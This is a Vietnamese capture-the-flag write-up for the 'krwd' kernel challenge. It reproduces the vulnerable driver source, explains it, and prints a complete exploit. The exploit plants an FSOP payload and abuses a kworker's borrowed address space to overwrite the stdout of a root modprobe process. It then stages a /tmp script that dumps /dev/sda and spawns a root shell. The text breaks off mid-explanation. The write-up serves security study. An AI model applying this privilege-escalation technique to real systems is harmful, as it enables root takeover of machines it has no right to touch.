# krwd - TRX CTF 2026

### Source code

```c
#include <linux/init.h>
#include <linux/module.h>
#include <linux/device.h>
#include <linux/kernel.h>
#include <linux/version.h>
#include <linux/uaccess.h>
#include <linux/ioctl.h>
#include <linux/fs.h>
#include <linux/cred.h>
#include <linux/namei.h>
#include <linux/mutex.h>
#include <linux/sched.h>
#include <linux/workqueue.h>
#include <linux/jiffies.h>

MODULE_LICENSE("GPL");

#define CHALL_DEVICE_NAME           "chall"
#define CHALL_DEVICE_CLASS_NAME     "chall_class"

/* IOCTL command definitions */
#define IOCTL_CHALL_MAGIC               'E'
#define IOCTL_CHALL_ADD_REQUEST         _IOW(IOCTL_CHALL_MAGIC, 0, struct urequest *)
#define IOCTL_CHALL_SET_WORK            _IOW(IOCTL_CHALL_MAGIC, 3, struct urequest *)

#define CHALL_KBUF_SIZE                 0x0400
#define CHALL_KBUFS_MAX_SIZE            0x0050
#define CHALL_KREQUESTS_MAX_SIZE        0x0020


static int                        chall_major;
static struct class              *chall_dev_class  = NULL;
static struct device             *chall_dev        = NULL;

static int     chall_open(struct inode *inodep, struct file *filep);
static int     chall_release(struct inode *inodep, struct file *filep);
static long    chall_ioctl(struct file *filep, unsigned int cmd, unsigned long arg);

static DEFINE_MUTEX(chall_ctx_mutex);

static const struct file_operations chall_fops = {
    .open           = chall_open,
    .release        = chall_release,
    .unlocked_ioctl = chall_ioctl,
};


enum krequest_type {
    TYPE_READ,      
    TYPE_WRITE,
    TYPE_DELETE,
    TYPE_SET_WORK       
};

enum krequest_status {
    REQ_FREE,
    REQ_PENDING
};

union request_info {
    struct {
        size_t size;
        char* __user ubuf;
        size_t kbuf_idx;
    } rw;
        
    struct {
        size_t kbuf_idx;
    } delete;

    struct {
        size_t kreq_idx;
        unsigned long time;
    } work;
};

struct krequest {
    pid_t pid;
    uid_t uid;
    gid_t gid;
    enum krequest_type type;
    enum krequest_status status;
    union request_info info;
    struct delayed_work dwork;
};

struct urequest {
    enum krequest_type type;
    union request_info info;
    size_t req_idx;
};

enum kbuf_status {
    KBUF_FREE,
    KBUF_IN_USE
};

struct kbuf {
    pid_t pid;
    uid_t uid;
    gid_t gid;
    enum kbuf_status status;
    char buf[CHALL_KBUF_SIZE];
};

static struct krequest krequests[CHALL_KREQUESTS_MAX_SIZE] = {0};
static struct kbuf kbufs[CHALL_KBUFS_MAX_SIZE] = {0};

static long check_perms(struct krequest* kreq){
    size_t kbuf_idx;

    
    switch (kreq->type){
    case TYPE_READ:
    case TYPE_WRITE:
    case TYPE_DELETE:
        kbuf_idx = (kreq->type == TYPE_DELETE)? kreq->info.delete.kbuf_idx : kreq->info.rw.kbuf_idx;

        if(kbuf_idx >= CHALL_KBUFS_MAX_SIZE)
            return -EINVAL;

            
        if (kbufs[kbuf_idx].status == KBUF_FREE)
            return 0;

        if(kreq->uid == 0 && kreq->gid == 0)
            return 0;

        if (kbufs[kbuf_idx].uid != kreq->uid ||
            kbufs[kbuf_idx].gid != kreq->gid ||
            kbufs[kbuf_idx].pid != kreq->pid)
            return -EPERM;
        break;
    default:
        return -EINVAL;
    }

    return 0;
}

static void request_handler(struct work_struct* work)
{
    /* Get the request */
    struct krequest* kreq;
    struct kbuf* kbuf;
    size_t kbuf_idx;

    mutex_lock(&chall_ctx_mutex);

    kreq = container_of(work, struct krequest, dwork.work);

    if(check_perms(kreq) != 0)
        goto handler_exit;

    kbuf_idx = (kreq->type == TYPE_DELETE)? kreq->info.delete.kbuf_idx : kreq->info.rw.kbuf_idx;
    
    kbuf = &kbufs[kbuf_idx];

    if(kbuf->status == KBUF_FREE) {
        kbuf->status = KBUF_IN_USE;
        kbuf->uid = kreq->uid;
        kbuf->gid = kreq->gid;
        kbuf->pid = kreq->pid;
    }

    switch (kreq->type) {
    case TYPE_READ:
        if(copy_to_user(kreq->info.rw.ubuf, kbuf->buf, (kreq->info.rw.size < CHALL_KBUF_SIZE)? kreq->info.rw.size : CHALL_KBUF_SIZE))
            goto handler_exit;
        break;
    case TYPE_WRITE:
        if(copy_from_user(kbuf->buf, kreq->info.rw.ubuf, (kreq->info.rw.size < CHALL_KBUF_SIZE)? kreq->info.rw.size : CHALL_KBUF_SIZE))
            goto handler_exit;
        break;
    case TYPE_DELETE:
        kbuf->status = KBUF_FREE;
        break;
    default:
        break;
    }

handler_exit:
    mutex_unlock(&chall_ctx_mutex);
    kreq->status = REQ_FREE;
}

static long request_add(struct urequest* ureq)
{
    long fidx, i;
    
    for (i = 0, fidx = -1; i < CHALL_KREQUESTS_MAX_SIZE; ++i) {
        if (krequests[i].status == REQ_FREE){
            fidx = i;
            break;
        }
    }

    if(fidx == -1)
        return fidx;
    
    switch (ureq->type) {
    case TYPE_READ:
    case TYPE_WRITE:
    case TYPE_DELETE:
        krequests[fidx].uid = from_kuid(current_user_ns(), current_uid());
        krequests[fidx].gid = from_kgid(current_user_ns(), current_gid());
        krequests[fidx].pid = task_pid_nr(current);
        krequests[fidx].type = ureq->type;
        krequests[fidx].status = REQ_PENDING;
        krequests[fidx].info = ureq->info;
        break;
    default:
        return -1;
    }

    ureq->req_idx = fidx;

    return 0;
}

static long chall_ioctl(struct file *filep, unsigned int cmd, unsigned long arg)
{
    struct urequest ureq;
    long r = 0;

    mutex_lock(&chall_ctx_mutex);

    if (copy_from_user(&ureq, (struct urequest *)arg, sizeof(struct urequest)) != 0){
        r = -EFAULT;
        goto ioctl_exit;
    }
    
    switch (cmd) {
    case IOCTL_CHALL_ADD_REQUEST:
        if (request_add(&ureq) != 0){
            r = -ENOSPC;
            goto ioctl_exit;
        }
        
        if (copy_to_user((struct urequest * )arg, &ureq, sizeof(struct urequest)) != 0){
            r = -EFAULT;
            goto ioctl_exit;
        }

        break;
    case IOCTL_CHALL_SET_WORK:
        if (ureq.type != TYPE_SET_WORK || ureq.info.work.kreq_idx >= CHALL_KREQUESTS_MAX_SIZE){
            r = -EINVAL;
            goto ioctl_exit;
        }        
        /* Set async work*/
        INIT_DELAYED_WORK(&krequests[ureq.info.work.kreq_idx].dwork, request_handler);
        schedule_delayed_work(&krequests[ureq.info.work.kreq_idx].dwork, msecs_to_jiffies(ureq.info.work.time));
        break;
    default:
        r = -EINVAL;
    }

ioctl_exit:
    mutex_unlock(&chall_ctx_mutex);
    return r;
}

static int __init chall_init(void)
{
    unsigned long i;

    printk(KERN_INFO "chall: Initializing driver\n");

    chall_major = register_chrdev(0, CHALL_DEVICE_NAME, &chall_fops);
    if (chall_major < 0) {
        printk(KERN_ALERT "chall: Failed to register char device (%d)\n", chall_major);
        return chall_major;
    }
    printk(KERN_INFO "chall: Registered with major number %d\n", chall_major);

    chall_dev_class = class_create(CHALL_DEVICE_CLASS_NAME);

    if (IS_ERR(chall_dev_class)) {
        unregister_chrdev(chall_major, CHALL_DEVICE_NAME);
        printk(KERN_ALERT "chall: Failed to create device class\n");
        return PTR_ERR(chall_dev_class);
    }
    printk(KERN_INFO "chall: Device class created\n");

    chall_dev = device_create(chall_dev_class, NULL, MKDEV(chall_major, 0), NULL, CHALL_DEVICE_NAME);
    if (IS_ERR(chall_dev)) {
        class_destroy(chall_dev_class);
        unregister_chrdev(chall_major, CHALL_DEVICE_NAME);
        printk(KERN_ALERT "chall: Failed to create device\n");
        return PTR_ERR(chall_dev);
    }
    printk(KERN_INFO "chall: Device ready\n");

    for (i = 0; i < CHALL_KREQUESTS_MAX_SIZE; ++i)
        krequests[i].status = REQ_FREE;

    for (i = 0; i < CHALL_KBUFS_MAX_SIZE; ++i)
        kbufs[i].status = KBUF_FREE;
    
    return 0;
}

static void __exit chall_exit(void)
{
    device_destroy(chall_dev_class, MKDEV(chall_major, 0));
    class_unregister(chall_dev_class);
    class_destroy(chall_dev_class);
    unregister_chrdev(chall_major, CHALL_DEVICE_NAME);
    printk(KERN_INFO "chall: Driver unloaded\n");
}

static int chall_open(struct inode *inodep, struct file *filep)
{
    
    printk(KERN_INFO "chall: Device opened\n");
    return 0;
}

static int chall_release(struct inode *inodep, struct file *filep)
{   
    printk(KERN_INFO "chall: Device closed\n");
    return 0;
}

module_init(chall_init);
module_exit(chall_exit);

```

### Program Flow
Mục đích của dev này là để lưu dữ liệu vào kernel buffer, đọc lại dữ liệu và xóa dữ liệu sau một khoảng thời gian nhất định. </br>

Đầu tiên ta hiểu 2 mảng dữ liệu chính
```c
static struct krequest krequests[CHALL_KREQUESTS_MAX_SIZE] = {0};
static struct kbuf kbufs[CHALL_KBUFS_MAX_SIZE] = {0};
```
#### Struct krequest
krequest là nơi để lưu yêu cầu của user, tổng cộng 32 request slot,krequest sẽ lưu những thứ như sau:

```c
struct krequest {
    pid_t pid; //id của task sở hữu buffer
    uid_t uid; //id của người dùng buffer
    gid_t gid; //id của group dùng buffer
    enum krequest_type type; //loại yêu cầu
    enum krequest_status status; //trạng thái krequest
    union request_info info; //info chi tiết
    struct delayed_work dwork; //đối tượng quản lý delayed work
};
```

Tại sao cần info chứ không chỉ cần type: </br>

nếu chỉ có: </br>
`req.type = TYPE_READ;`

Kernel biết cần đọc dữ liệu, nhưng không biết:
- Đọc từ kernel buffer nào?
- Đọc bao nhiêu byte?
- Đọc xong thì đưa dữ liệu vào đâu?
Vì vậy cần thêm info:

```c
req.type = TYPE_READ;

req.info.rw.size = 32;
req.info.rw.ubuf = user_buffer;
req.info.rw.kbuf_idx = 2;
```

Các req có thể thực hiện là:

```c
enum krequest_type {
    TYPE_READ,       //Đọc  
    TYPE_WRITE,      //Ghi
    TYPE_DELETE,     //Xóa
    TYPE_SET_WORK    //Thiết lập lịch xử lý req 
};
```
Từ đó kernel có thể check biến này để biết nên làm gì </br>

Các trạng thái kreq gồm: 
```c
enum krequest_status {
    REQ_FREE,
    REQ_PENDING
};
enum kbuf_status {
    KBUF_FREE,
    KBUF_IN_USE
};
```
Lý do cần `krequest_status` là vì tính tiện dụng của nó, ta có thể dùng biến này để check hoặc duyệt nhanh, 1 ví dụ điển hình là:
```c
for (i = 0; i < CHALL_KREQUESTS_MAX_SIZE; ++i)
    krequests[i].status = REQ_FREE;   
    //cho tất cả các req được khởi tạo

for (i = 0; i < CHALL_KBUFS_MAX_SIZE; ++i)
    kbufs[i].status = KBUF_FREE;
    //cho tất cả các buf được khởi tạo
    // lần tới khi nếu cần tìm nhanh kreq đang rảnh, ta có thể
    // dùng vòng lặp để check nếu kbufs[i].status/krequests[i].status = _FREE thì lấy index đó để allocate luôn 
```
kreq có các info như sau:
```c
union request_info {
    struct {
        size_t size;
        //số byte cần đọc hoặc ghi
        char* __user ubuf;
        //ptr trỏ tới user buffer
        size_t kbuf_idx;
        //index của kbuf cần thao tác
    } rw;

    struct {
        size_t kbuf_idx;
        //index kbuf cần xóa
    } delete;

    struct {
        size_t kreq_idx;
        //index các kreq cần lên lịch
        unsigned long time;
        //thực thi kreq[i] sau time(ms)
    } work;
};
```
#### Struct kbuf
kbuf chứa dữ liệu thực sự, gồm 80 kbuf slot </br>
Kernel buffer chứa các dữ liệu sau:
```c
struct kbuf {
    pid_t pid;//id process
    uid_t uid;//id user
    gid_t gid;//id group
    enum kbuf_status status;  //trạng thái buffer
    char buf[CHALL_KBUF_SIZE];//vùng nhớ chứa dữ liệu là 0x0400
};
```
#### Struct urequest
Ta có thể tương tác với dev của kernel thông qua ioctl() </br>

```c
static const struct file_operations chall_fops = {
    .open           = chall_open,
    .release        = chall_release,
    .unlocked_ioctl = chall_ioctl,
};
```

Struct này giúp Linux biết cần gọi hàm kernel nào khi userland thao tác với /dev/chall.

userland gọi open(), kernel gọi chall_open() </br>
userland gọi ioctl(), kernel gọi chall_ioctl()</br>
userland gọ iclose(), kernel gọi chall_release() </br>

Từ đó, ta tạo struct này ở binary bình thường, từ đó tạo req lên /dev của kernel:

```c
struct urequest {
    enum krequest_type type;  //loại req
    union request_info info;  //info req
    size_t req_idx;           //index req
};
```
giả sử ta có thể gọi: </br>

`ioctl(dev, IOCTL_CHALL_ADD_REQUEST, &rureq)` </br>

với </br>

```c
//copy từ userbuf vào kbuf
 struct urequest rureq = {
        .type = TYPE_WRITE,  //write
        .info = {
            .rw = {
                .kbuf_idx = 0, //kbuf index 0
                .size = sizeof(payload) * sizeof(unsigned long),
                //ghi bao nhiêu
                .ubuf = (void *)payload
                //ptr trỏ tới userbuf
            }
        }
    };
```
để tạo req rồi set work</br>

`ioctl(dev, IOCTL_CHALL_SET_WORK, &rureq)`

với </br>

```c
rureq.type = TYPE_SET_WORK;
rureq.info.work.kreq_idx = rureq.req_idx;
rureq.info.work.time = 1000; 
//thực thi task này trong 1ms
```
#### Tìm hiểu sâu hơn về chương trình

Ban đầu chương trình sẽ gọi `module_init(chall_init);` khi mới install module, và ta sẽ khởi tạo module qua hàm chall_init </br>

```c
static int __init chall_init(void)
{
    unsigned long i;

    printk(KERN_INFO "chall: Initializing driver\n");
    //print info
    chall_major = register_chrdev(0, CHALL_DEVICE_NAME, &chall_fops);
    //register chardev
    //arg 1 là 0 - yêu cầu kernel tự cấp major number
    //arg 2 là tên dev
    //arg 3 là file-ops để xử lý các thao tác với thiết bị
    if (chall_major < 0) {
        printk(KERN_ALERT "chall: Failed to register char device (%d)\n", chall_major);
        return chall_major;
    }
    //nếu register thành công thì print info thành công
    printk(KERN_INFO "chall: Registered with major number %d\n", chall_major);

    chall_dev_class = class_create(CHALL_DEVICE_CLASS_NAME);
    // tạo class
    if (IS_ERR(chall_dev_class)) {
        unregister_chrdev(chall_major, CHALL_DEVICE_NAME);
        printk(KERN_ALERT "chall: Failed to create device class\n");
        return PTR_ERR(chall_dev_class);
    }
    //nếu lỗi thì unregister và in lỗi
    printk(KERN_INFO "chall: Device class created\n");

    chall_dev = device_create(chall_dev_class, NULL, MKDEV(chall_major, 0), NULL, CHALL_DEVICE_NAME);
    //tạo dev    
    if (IS_ERR(chall_dev)) {
        class_destroy(chall_dev_class);
        unregister_chrdev(chall_major, CHALL_DEVICE_NAME);
        printk(KERN_ALERT "chall: Failed to create device\n");
        return PTR_ERR(chall_dev);
    }
    //nếu lỗi thì trả output lỗi
    printk(KERN_INFO "chall: Device ready\n");

    for (i = 0; i < CHALL_KREQUESTS_MAX_SIZE; ++i)
        krequests[i].status = REQ_FREE;
    //duyệt kreq để khởi tạo
      for (i = 0; i < CHALL_KBUFS_MAX_SIZE; ++i)
        kbufs[i].status = KBUF_FREE;
    //duyệt kbuf để khởi tạo
    return 0;
}
```

Khi ta mở chương trình, kernel sẽ gọi:

```c
static int chall_open(struct inode *inodep, struct file *filep)
{
    
    printk(KERN_INFO "chall: Device opened\n");
    return 0;
}

Overview về hàm ioctl, hàm quan trọng nhất của chúng ta:

```c

static long check_perms(struct krequest* kreq){
    size_t kbuf_idx;

    
    switch (kreq->type){
    case TYPE_READ:
    case TYPE_WRITE:
    case TYPE_DELETE:
        kbuf_idx = (kreq->type == TYPE_DELETE)? kreq->info.delete.kbuf_idx : kreq->info.rw.kbuf_idx;

        if(kbuf_idx >= CHALL_KBUFS_MAX_SIZE)
            return -EINVAL;
        //check index
            
        if (kbufs[kbuf_idx].status == KBUF_FREE)
            return 0;
        //check index buf xem có đang free không
        if(kreq->uid == 0 && kreq->gid == 0)
            return 0;
        //neu uid = 0 thi tra 0??
        if (kbufs[kbuf_idx].uid != kreq->uid ||
            kbufs[kbuf_idx].gid != kreq->gid ||
            kbufs[kbuf_idx].pid != kreq->pid)
            return -EPERM;
        break;
        //nếu sai quyền thì trả errcode
    default:
        return -EINVAL;
    }

    return 0;
}

static void request_handler(struct work_struct* work)
{
    /* Get the request */
    struct krequest* kreq;
    struct kbuf* kbuf;
    size_t kbuf_idx;

    mutex_lock(&chall_ctx_mutex);

    kreq = container_of(work, struct krequest, dwork.work);

    if(check_perms(kreq) != 0)
        goto handler_exit;

    kbuf_idx = (kreq->type == TYPE_DELETE)? kreq->info.delete.kbuf_idx : kreq->info.rw.kbuf_idx;
    
    kbuf = &kbufs[kbuf_idx];

    if(kbuf->status == KBUF_FREE) {
        kbuf->status = KBUF_IN_USE;
        kbuf->uid = kreq->uid;
        kbuf->gid = kreq->gid;
        kbuf->pid = kreq->pid;
    }

    switch (kreq->type) {
    case TYPE_READ:
        if(copy_to_user(kreq->info.rw.ubuf, kbuf->buf, (kreq->info.rw.size < CHALL_KBUF_SIZE)? kreq->info.rw.size : CHALL_KBUF_SIZE))
            goto handler_exit;
        break;
    case TYPE_WRITE:
        if(copy_from_user(kbuf->buf, kreq->info.rw.ubuf, (kreq->info.rw.size < CHALL_KBUF_SIZE)? kreq->info.rw.size : CHALL_KBUF_SIZE))
            goto handler_exit;
        break;
    case TYPE_DELETE:
        kbuf->status = KBUF_FREE;
        break;
    default:
        break;
    }

handler_exit:
    mutex_unlock(&chall_ctx_mutex);
    kreq->status = REQ_FREE;
}

static long request_add(struct urequest* ureq)
{
    long fidx, i;
    //khai báo free index và index
    for (i = 0, fidx = -1; i < CHALL_KREQUESTS_MAX_SIZE; ++i) {
        if (krequests[i].status == REQ_FREE){
            fidx = i;
            break;
        }
    }
    //duyệt xem có cái nào free thì allocate luôn cái đó
    if(fidx == -1)
        return fidx;
    //duyệt thất bại thì trả errcode
    switch (ureq->type) {
    case TYPE_READ:
    case TYPE_WRITE:
    case TYPE_DELETE:
        krequests[fidx].uid = from_kuid(current_user_ns(), current_uid());
        krequests[fidx].gid = from_kgid(current_user_ns(), current_gid());
        krequests[fidx].pid = task_pid_nr(current);
        krequests[fidx].type = ureq->type;
        krequests[fidx].status = REQ_PENDING;
        krequests[fidx].info = ureq->info;
        break;
    default:
        return -1;
    }
    //tạo req, lấy từng cái req của user để cho vào kernel req
    ureq->req_idx = fidx;
    //trả về vị trí của request vừa được đăng ký trong mảng krequests
    return 0;
}

static long chall_ioctl(
    struct file *filep, 
    //open() dev sẽ trả về 1 struct file đại diện cho lần mở file này
    //chương trình tìm fd  
    unsigned int cmd, 
    //request cmd nhận nguyên CMD_REQUEST
    unsigned long arg
    //arg nhận &request bên userland
    //tương ứng với ioctl(fd, CMD_REQUEST, &req); bên userland
)
{
    struct urequest ureq;
    //khai báo user_request
    long r = 0;

    mutex_lock(&chall_ctx_mutex);
    //khai báo khóa mutex 
    /*
    mutex là một cơ chế khóa, đảm bảo tại một thời điểm chỉ có một thread được truy cập
    vào vùng tài nguyên cần bảo vệ
    DEFINE_MUTEX(lock): khai báo và khởi tạo mutex.
    mutex_lock(&lock): chiếm khóa. Nếu thread khác đang giữ khóa, thread hiện tại phải chờ.
    mutex_unlock(&lock): giải phóng khóa để thread khác có thể chiếm khóa.
    */

    if (copy_from_user(&ureq, (struct urequest *)arg, sizeof(struct urequest)) != 0){
        r = -EFAULT;
        goto ioctl_exit;
    }
    //copy user_request vào biến arg của kernel
    switch (cmd) {
    case IOCTL_CHALL_ADD_REQUEST:
        //add req
        if (request_add(&ureq) != 0){
            r = -ENOSPC;
            goto ioctl_exit;
        }
        //nếu fail thì trả err
        
        if (copy_to_user((struct urequest * )arg, &ureq, sizeof(struct urequest)) != 0){
            r = -EFAULT;
            goto ioctl_exit;
        }
        //trả lại data
        break;
    case IOCTL_CHALL_SET_WORK:
        //check xem có phải là req set không
        if (ureq.type != TYPE_SET_WORK || ureq.info.work.kreq_idx >= CHALL_KREQUESTS_MAX_SIZE){
            r = -EINVAL;
            goto ioctl_exit;
        }

        //set work
        INIT_DELAYED_WORK(&krequests[ureq.info.work.kreq_idx].dwork, request_handler);
        schedule_delayed_work(&krequests[ureq.info.work.kreq_idx].dwork, msecs_to_jiffies(ureq.info.work.time));
        break;
    default:
        r = -EINVAL;
    }

ioctl_exit:
    mutex_unlock(&chall_ctx_mutex);
    //bỏ mutex
    return r;
}
```

Khi đóng fd, kernel sẽ gọi:

```c
static int chall_release(struct inode *inodep, struct file *filep)
{   
    printk(KERN_INFO "chall: Device closed\n");
    return 0;
}
```

Khi thoát module, kernel sẽ gọi:

```c
static void __exit chall_exit(void)
{
    device_destroy(chall_dev_class, MKDEV(chall_major, 0));
    // hủy dev
    class_unregister(chall_dev_class);
    // hủy class
    class_destroy(chall_dev_class);
    //unregis char dev
    unregister_chrdev(chall_major, CHALL_DEVICE_NAME);
    //noti/info
    printk(KERN_INFO "chall: Driver unloaded\n");
}
```


### Exploit flow

#### Exploit Script:

```c
#include <string.h>

#define IOCTL_CHALL_MAGIC               'E'
#define IOCTL_CHALL_ADD_REQUEST         _IOW(IOCTL_CHALL_MAGIC, 0, struct urequest *)
#define IOCTL_CHALL_SET_WORK            _IOW(IOCTL_CHALL_MAGIC, 3, struct urequest *)

#define DEV                             "/dev/chall"

#define CHALL_KBUF_SIZE                 0x0400
#define CHALL_KBUFS_SIZE                0x0050
#define CHALL_KREQUESTS_MAX_SIZE        0x0020

#define STDOUT_ADDRESS                  0x657440

enum krequest_type {
    TYPE_READ,
    TYPE_WRITE,
    TYPE_DELETE,
    TYPE_SET_WORK
};

enum krequest_status {
    REQ_PENDING,
    REQ_FREE
};

union request_info {
    struct {
        size_t size;
        char *ubuf;
        size_t kbuf_idx;
    } rw;

    struct {
        size_t kbuf_idx;
    } delete;

    struct {
        size_t kreq_idx;
        unsigned long time;
    } work;
};

struct urequest {
    enum krequest_type type;
    union request_info info;
    size_t req_idx;
};

__attribute__((constructor))
void init(void)
{
    setbuf(stdout, NULL);
    setbuf(stdin, NULL);
    setbuf(stderr, NULL);

    system("rm -f /tmp/e");
    system("echo -ne '#!/bin/sh\ncat /dev/sda > /tmp/flag.txt\n' > /tmp/e");
    system("chmod +x /tmp/e");

    printf("[*] prepared /tmp/e\n");

    if (getuid() == 0) {
        printf("[+] uid=0\n");
        system("/bin/sh");
    }
}

int main(void)
{
    int dev;

    unsigned long fsop_payload[] = {
        *(unsigned long *)"/tmp/e\0",
        6648880ul,
        6648880ul,
        6648880ul,
        6648880ul,
        6648880ul,
        6648880ul,
        6648880ul,
        6648880ul,
        0ul,
        0ul,
        0ul,
        0ul,
        6649376ul,
        1ul,
        18446744073709551615ul,
        0ul,
        6681808ul,
        18446744073709551615ul,
        0ul,
        6649120ul,
        0ul,
        0ul,
        0ul,
        4294967295ul,
        0ul,
        0ul,
        6649120ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul,
        4347264ul
    };

    fsop_payload[5] += 1;

    char *tmp_buf = (char *)STDOUT_ADDRESS;

    printf("[*] fsop payload=%p\n", fsop_payload);
    printf("[*] fsop size=0x%zx\n", sizeof(fsop_payload));
    printf("[*] stdout target=%p\n", tmp_buf);

    dev = open(DEV, O_RDWR);

    if (dev < 0)
        err(1, "open");

    printf("[+] opened %s, fd=%d\n", DEV, dev);

    struct urequest write_request = {
        .type = TYPE_WRITE,
        .info = {
            .rw = {
                .kbuf_idx = 0,
                .size = sizeof(fsop_payload),
                .ubuf = (void *)fsop_payload
            }
        }
    };

    printf("[*] adding TYPE_WRITE request\n");

    if (ioctl(dev, IOCTL_CHALL_ADD_REQUEST, &write_request) != 0)
        err(1, "ioctl add write");

    printf("[+] TYPE_WRITE request=%zu\n", write_request.req_idx);

    write_request.type = TYPE_SET_WORK;
    write_request.info.work.kreq_idx = write_request.req_idx;
    write_request.info.work.time = 1000;

    printf("[*] scheduling TYPE_WRITE request=%zu delay=%lu\n",
           write_request.info.work.kreq_idx,
           write_request.info.work.time);

    if (ioctl(dev, IOCTL_CHALL_SET_WORK, &write_request) != 0)
        err(1, "ioctl schedule write");

    sleep(1);

    printf("[*] adding %d TYPE_READ requests\n",
           CHALL_KREQUESTS_MAX_SIZE - 1);

    for (int i = 0; i < CHALL_KREQUESTS_MAX_SIZE - 1; i++) {
        struct urequest read_request = {
            .type = TYPE_READ,
            .info = {
                .rw = {
                    .kbuf_idx = 0,
                    .size = PAGE_SIZE,
                    .ubuf = tmp_buf
                }
            }
        };

        if (ioctl(dev, IOCTL_CHALL_ADD_REQUEST, &read_request) != 0)
            err(1, "ioctl add read");

        read_request.type = TYPE_SET_WORK;
        read_request.info.work.kreq_idx = read_request.req_idx;
        read_request.info.work.time = 1000 + i * 10;

        if (ioctl(dev, IOCTL_CHALL_SET_WORK, &read_request) != 0)
            err(1, "ioctl schedule read");

        printf("[*] TYPE_READ[%d] request=%zu target=%p delay=%lu\n",
               i,
               read_request.info.work.kreq_idx,
               tmp_buf,
               read_request.info.work.time);
    }

    puts("[*] starting modprobe trigger");

    if (fork() != 0) {
        sleep(5);
        puts("[*] spawning shell");
        system("/bin/sh");
    } else {
        puts("[*] socket spam started");

        for (;;) {
            socket(22, SOCK_DGRAM, 0);
        }
    }

    close(dev);
    return 0;
}
```

```c
/* include/linux/sched.h */

struct task_struct {
    /* ... */

    struct mm_struct *mm;
    struct mm_struct *active_mm;

    /* ... */
};
```
```c
/* include/linux/mm_types.h */

struct mm_struct {
    struct {
        struct {
            atomic_t mm_count;
        } ____cacheline_aligned_in_smp;

        struct maple_tree mm_mt;

        unsigned long mmap_base;
        unsigned long mmap_legacy_base;
        unsigned long task_size;

        pgd_t *pgd;

        atomic_t mm_users;

        /* ... */
    } __randomize_layout;

    unsigned long cpu_bitmap[];
};
```

Lỗi nằm ở chỗ TYPE_READ không gọi copy_to_user() ngay lúc process gửi request. Ta biết rằng request chỉ được lưu lại trong driver, sau đó mới được đưa vào workqueue để kworker xử lý:
```c
case TYPE_READ:
    copy_to_user(
        kreq->info.rw.ubuf,
        kbuf->buf,
        ...
    );
```
kreq->info.rw.ubuf là địa chỉ ảo do process exploit cung cấp. Ta có thể theo dõi địa chỉ này qua các bước:

request_add()        → process exploit gửi request
request_handler()    → kworker lấy request ra xử lý
copy_to_user()       → kworker dùng lại ubuf đã lưu

Ta biết rằng driver chỉ lưu con trỏ ubuf, nhưng không lưu hoặc kiểm tra address space tương ứng với con trỏ đó. Theo đó, process exploit chỉ cung cấp một địa chỉ ở context của nó, còn kworker sẽ dùng lại địa chỉ này ở thời điểm khác. Vì vậy, cùng một giá trị ubuf có thể được dùng trong vùng nhớ khác với vùng nhớ ban đầu; điều này xảy ra vì kworker không nhất thiết đang dùng cùng address space với process exploit.

Ta biết rằng kernel thread không có mm riêng. Nó phải mượn active_mm của task khác khi chạy; active_mm là con trỏ tới address space mà task đang tạm thời sử dụng. Vì vậy, cùng một địa chỉ ảo có thể được dịch theo address space khác nhau tùy thời điểm; trong bài này, ta muốn địa chỉ 0x657440 được dịch theo address space của modprobe.

modprobe là chương trình userland dùng để kernel tự động nạp kernel module khi cần.

Ta biết rằng các thread cùng process thường chia sẻ mm_struct. Theo đó, khi kworker mượn context của modprobe, nó có thể dùng cùng address space với modprobe.

Trong bài này, /sbin/modprobe là symlink tới BusyBox, chạy với quyền root và tồn tại rất ngắn. Exploit spam socket(22, ...) để kernel khởi chạy nó, rồi chờ một TYPE_READ chạy đúng lúc kworker đang dùng address space của modprobe.

Ta có nhiều TYPE_READ được đặt sau TYPE_WRITE để tăng khả năng một request chạy đúng lúc modprobe đang tồn tại. Vì vậy, chỉ cần một TYPE_READ rơi đúng vào khoảng thời gian này thì copy_to_user() có thể dùng địa chỉ 0x657440 để ghi đè _IO_2_1_stdout_ của modprobe.

TYPE_WRITE được SET_WORK trước, rồi sau sleep(1) mới đến các TYPE_READ. Theo đó, TYPE_WRITE đưa fsop_payload vào kbuf trước; các TYPE_READ chạy sau sẽ lấy dữ liệu từ kbuf này để ghi vào địa chỉ 0x657440.

Như vậy, phần đầu của exploit đưa payload vào kbuf; phần sau mới dùng payload đó để ghi vào stdout của modprobe. Điểm quan trọng là TYPE_WRITE và TYPE_READ không cần chạy cùng lúc: TYPE_WRITE hoàn tất trước, còn TYPE_READ mới cần rơi đúng vào lúc modprobe đang chạy.

lý do fsop_payload được ghi vào là vì:
```c
// copy từ kbuf vào info.rw.ubuf
case TYPE_READ:
    if (copy_to_user(
            kreq->info.rw.ubuf,
            kbuf->buf,
            (kreq->info.rw.size < CHALL_KBUF_SIZE)
                ? kreq->info.rw.size
                : CHALL_KBUF_SIZE))
        goto handler_exit;
    break;
```
1.TYPE_WRITE

.type = TYPE_WRITE,
.info.rw = {
    .kbuf_idx = 0,
    .size = sizeof(fsop_payload),
    .ubuf = fsop_payload
}

Request này chạy trước để đưa:

fsop_payload -> kbufs[0].buf

2.TYPE_READ
```c
.type = TYPE_READ,
.info.rw = {
    .kbuf_idx = 0,
    .size = PAGE_SIZE,
    .ubuf = (void *)0x657440
}
```
Request này chạy sau để đưa:

kbufs[0].buf -> _IO_2_1_stdout_

Bug không phải hai request chạy cùng lúc. TYPE_WRITE hoàn tất trước. Vấn đề xảy ra khi TYPE_READ được schedule dưới dạng workqueue, rồi chạy đúng lúc /sbin/modprobe đang tồn tại. Khi đó copy_to_user() dùng active_mm của modprobe, nên địa chỉ 0x657440 được hiểu là địa chỉ trong modprobe.

TYPE_SET_WORK chỉ dùng để schedule hai request trên. Exploit tạo một TYPE_WRITE và nhiều TYPE_READ, rồi spam modprobe để tăng xác suất workqueue chạy trong address space của nó.

Từ các bước trên, thứ tự chạy của exploit là:

Flow:

1. Exploit schedule TYPE_WRITE
   → kworker chạy
   → fsop_payload được chép vào kbuf[0].buf

2. Exploit schedule 31 TYPE_READ

3. socket(22, ...)
   → kernel tạo process modprobe

4. modprobe đang chạy:
   modprobe->mm = M
   modprobe->active_mm = M

5. Scheduler chuyển từ modprobe sang kworker:
   kworker->mm = NULL
   kworker->active_mm = M

6. kworker xử lý TYPE_READ:
